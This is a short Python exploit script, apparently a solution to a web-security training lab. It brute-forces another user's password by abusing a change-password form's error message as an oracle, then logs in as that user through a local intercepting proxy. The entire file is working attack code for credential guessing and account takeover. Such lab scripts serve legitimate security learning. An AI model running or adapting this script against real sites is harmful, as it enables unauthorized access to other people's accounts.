import requests
import sys
import urllib3
import hashlib
import base64
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

proxies={'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

def auth_bypass(s,url):
	data={'username':'wiener','password':'peter'}
	r=s.post(url+'/login',data=data,verify=False,proxies=proxies)
	with open("password.txt","r") as f:
		for passwd in f:
			correct_pass=""
			password=passwd.strip()
			data={'username':'carlos','current-password':password,'new-password-1':'donotmatch','new-password-2':'match'}
			res=s.post(url+"/my-account/change-password",data=data,verify=False,proxies=proxies)
			print(f"[+] Trying password {password}")
			if "New passwords do not match" in res.text:
				correct_pass+=password
				break
		data={'username':'carlos','password':correct_pass}
		response=s.post(url+'/login',data=data,verify=False,proxies=proxies)
		if "Log out" in response.text:
			print("[+] Successfully logged in as carlos with password ",passwd)
			sys.exit(-1)
	print("[-] Not successful")
if __name__ == "__main__":
	if len(sys.argv) != 2:
		print(f"[+] Usage python3 {sys.argv} https://vulnserver.com")
		sys.exit(-1)
	url=sys.argv[1].rstrip("/")
	s=requests.Session()
	auth_bypass(s,url)
